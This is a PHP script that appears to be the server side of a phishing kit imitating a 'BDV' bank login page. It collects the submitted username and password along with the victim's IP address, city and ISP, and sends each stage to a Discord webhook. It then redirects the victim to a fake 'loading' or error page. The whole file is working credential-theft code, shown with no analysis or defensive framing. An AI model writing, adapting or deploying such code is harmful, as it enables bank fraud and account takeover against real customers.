<?php
error_reporting(0);
require 'config.php';
session_start();

$nombre = isset($_POST['nombre']) ? trim($_POST['nombre']) : '';
$contra = isset($_POST['contra']) ? trim($_POST['contra']) : '';
$tipo   = isset($_POST['tipo'])   ? trim($_POST['tipo'])   : 'personal';

$ip  = get_real_ip();
$loc = get_location($ip);

$tipoLabel = ($tipo === 'empresa') ? '🏢 Empresarial' : '👤 Personal';

if (!empty($nombre)) {
    $_SESSION['nombre'] = $nombre;
    $_SESSION['tipo']   = $tipo;
}

if (!empty($nombre) && empty($contra)) {
    enviarADiscord("🏦 BDV Login — Fase 1 · Usuario", [
        "🔖 Tipo de Cuenta" => "``$tipoLabel``",
        "👤 Usuario"        => "``$nombre``",
        "📍 Ciudad"         => "``{$loc['linea']}``",
        "🌐 IP"             => "``{$loc['ip']}``",
        "📡 Proveedor"      => "``{$loc['isp']}``",
    ]);
    echo "OK";
    exit();
}

if (!empty($nombre) && !empty($contra)) {
    $tipoSesion = isset($_SESSION['tipo']) ? $_SESSION['tipo'] : $tipo;
    $tipoLabel  = ($tipoSesion === 'empresa') ? '🏢 Empresarial' : '👤 Personal';

    enviarADiscord("🔐 BDV Login — Fase 2 · Credenciales", [
        "🔖 Tipo de Cuenta" => "``$tipoLabel``",
        "👤 Usuario"        => "``$nombre``",
        "🔑 Contraseña"     => "``$contra``",
        "📍 Ciudad"         => "``{$loc['linea']}``",
        "🌐 IP"             => "``{$loc['ip']}``",
        "📡 Proveedor"      => "``{$loc['isp']}``",
    ]);

    $pattern = '/^(?=.*[A-Z])(?=.*\d).{8,}$/';
    if (!preg_match($pattern, $contra)) {
        header('Location: error.php');
        exit();
    }

    header('Location: cargando.html');
    exit();
}

header('Location: index.php');
exit();
?>
